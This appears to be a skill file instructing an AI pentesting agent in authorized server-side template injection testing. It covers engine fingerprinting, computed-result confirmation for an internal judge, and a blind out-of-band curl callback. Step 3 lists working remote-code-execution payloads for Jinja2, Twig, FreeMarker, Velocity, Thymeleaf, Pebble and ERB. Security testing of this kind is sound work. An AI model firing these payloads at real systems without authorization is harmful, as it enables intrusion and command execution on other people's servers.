---
name: ssti
description: "Invoke this skill when the task is authorized offensive testing for server-side template injection: detecting which template engine renders user input, confirming with a computed result (not a repeated expression), and escalating to RCE through engine-specific sandbox-escape chains (Jinja2, Twig, FreeMarker, Velocity, Thymeleaf, Smarty, ERB, Pebble)."
---

# SSTI: detect the engine, prove computation, escalate to execution

An expression reflected back unchanged is a lead; **an expression whose computed result appears where the expression itself was sent** is the finding, and command output in the answer is the escalation. The impact oracle (`agent/impact_judges.go`, `judgeSSTI`) refuses outright when every cited proof's answer merely repeats the expression verbatim with no result anywhere — a template engine serializing its own unprocessed object repr (`<Config {`, `<class `, `<module `, `<bound method `, a Java `java.lang.*` class name) counts as a result too, not only arithmetic. It also only accepts arithmetic on numbers of three or more digits each: `{{7*7}}` → `49` can appear on a page by coincidence, `{{491*487}}` → `239117` cannot.

## Step 1: find the sink and fingerprint the engine

Template injection needs user input to reach a template's *source*, not just its data context — a name field rendered through `"Hello, " + user_input` inside a template is normal string interpolation (XSS territory, not this), while `render_template_string(user_input)` or a template loaded from a user-controlled path/name is the actual sink. Look for: error pages/report generators, email-template preview features, "custom theme" or "custom field" inputs in CMS/admin panels, URL-building or filename-templating features, and any field whose output looks suspiciously computed (a name field that renders differently depending on special characters).

Probe with a short polyglot first, one request, reading which delimiter survives and what (if anything) changed in the output — don't send every engine's full syntax as separate requests before you have a signal:

`${7*7}{{7*7}}<%= 7*7 %>#{7*7}*{7*7}[[7*7]]${{7*7}}`

| Delimiter | Engine(s) |
|---|---|
| `{{ }}` | Jinja2 (Python), Twig (PHP), Go `text/template`/`html/template`, Handlebars (logic-less — usually not injectable the same way) |
| `${ }` | FreeMarker, Thymeleaf (also JSP EL if reflected into a JSP context) |
| `#{ }`, `*{ }` | Thymeleaf (Spring) |
| `<%= %>`, `<% %>` | ERB (Ruby), classic ASP, JSP scriptlets |
| `{% %}` | Jinja2/Twig/Liquid statement blocks (not expression output on their own — pair with `{{ }}` for the result) |
| `[[ ]]` | Smarty (configurable, check the app's actual delimiter), some custom engines |

Once you have a hit, confirm the specific engine with a feature only it has (Step 3), not just the delimiter, since several engines share `{{ }}`.

## Step 2: confirm with a computed result, not a repeated expression

Always use numbers with three or more digits in the arithmetic (`{{491*487}}`, never `{{7*7}}`) — this is not a style preference, it's what separates a real finding from a coincidence, and it's the exact bar the oracle checks. If the field also tolerates string output, concatenate or repeat a short marker (`{{ 'art' + 'ex' }}` / `{{ 'ex'*2 }}`) to get a distinctive string result instead of relying on arithmetic alone. If the response is blind (no rendered output channel at all), skip to Step 5.

## Step 3: engine-specific RCE escalation

Only attempt escalation once Step 2 is confirmed on that exact engine — a payload for the wrong engine just looks like another repeated-expression refusal.

- **Jinja2 (Python, Flask/Django-adjacent)**: walk the MRO from any object to reach `subprocess` or `os`: `{{ ''.__class__.__mro__[1].__subclasses__() }}` to enumerate, then index the `subprocess.Popen` (or similar) class and call it, e.g. `{{ self.__init__.__globals__.__builtins__.__import__('os').popen('id').read() }}` as a shorter path when `self` is in context. A `SandboxedEnvironment` blocks dunder-attribute access — if blocked, look for `|attr('__class__')` filter bypass or a sandbox-escape specific to the Jinja2 version in use.
- **Twig (PHP)**: `{{ _self.env.registerUndefinedFilterCallback("exec") }}{{ _self.env.getFilter("id") }}` (older Twig), or via `{{ ["id"]|map("system")|join }}` where `system`/similar is reachable as a filter/function. Twig's sandbox extension, where enabled, restricts allowed tags/filters/methods — check what's actually in the sandbox policy before assuming a payload is blocked.
- **FreeMarker (Java)**: `<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}` is the canonical RCE primitive via the `Execute` utility class.
- **Velocity (Java)**: `#set($e="e")$e.getClass().forName("java.lang.Runtime").getMethod("exec",$e.getClass().forName("java.lang.String")).invoke($e.getClass().forName("java.lang.Runtime").getMethod("getRuntime").invoke($null),"id")` — verbose because Velocity has no direct `Runtime.exec`, so the payload must reach it through reflection.
- **Thymeleaf (Spring)**: Spring EL (SpEL) expressions via `__${T(java.lang.Runtime).getRuntime().exec('id')}__::.x` in an expression-preprocessing context, or `${T(java.lang.Runtime).getRuntime().exec('id')}` where straight EL evaluation is reachable.
- **Pebble (Java)**: `{{ ('id').execute() }}` where the unrestricted extension/method reflection is enabled; version-dependent, check the specific Pebble version's known gadget.
- **ERB (Ruby)**: `<%= system('id') %>` or `` <%= `id` %> `` directly — ERB has no sandbox by default, so confirmation and RCE are usually the same step.

## Step 4: when the sandbox actually blocks execution

A sandboxed engine (Jinja2's `SandboxedEnvironment`, Twig's sandbox extension) that successfully blocks every Step 3 primitive is still a confirmed SSTI — report the computed-result proof from Step 2 as the finding, note the sandbox held, and only escalate further if a version-specific public sandbox-escape applies to the confirmed version (check it, don't guess one).

## Step 5: blind SSTI

When there's no rendered output channel (the result feeds a filename, a log line, a downstream system, never the HTTP response): use a time-based primitive if the engine's expression language can sleep (Python `{{ ''.__class__.__mro__[1].__subclasses__()...time.sleep(5) }}`-style chain once class-walking is confirmed by other means, or Velocity/FreeMarker equivalents), paired with a false/no-delay control exactly like the `sqli` skill's time-based methodology — or an out-of-band callback via `dnslog` once a code-execution primitive is confirmed (`os.popen('curl http://<canary>.<dnslog>/')`-style), never a public OAST service, matching every other skill's OOB policy this session.

## Boundaries

- Enumerate class hierarchies / reflection paths only as far as needed to confirm a working RCE primitive — run `id`/`whoami`/an equivalent read-only command, never a destructive one, as the PoC.
- OOB callbacks use `dnslog`, never a public callback service.
- A sandbox-escape payload specific to a public CVE is used only after confirming the exact engine version in use; don't fire version-specific exploits speculatively.

## Reporting bar

Cite the request that sent the expression and the answer that holds its *computed* result (a 3+ digit arithmetic product, a repeated/concatenated string marker, or a raw object repr/class name the engine itself produced) — `judgeSSTI` refuses outright when every cited answer only echoes the expression back unmodified. For RCE escalation, cite the command-output proof the same way the `sqli`/`ssrf` skills expect: the answer containing output your command produced, not something the page could show anyway.

## References

- PortSwigger Web Security Academy, Server-side template injection: the detection methodology and engine identification Steps 1–2 follow.
- HackTricks, SSTI: the engine-specific RCE payload catalog Step 3 draws from.
- `sqli` skill: the time-based blind confirmation pattern (delay + false-condition control) Step 5 reuses.
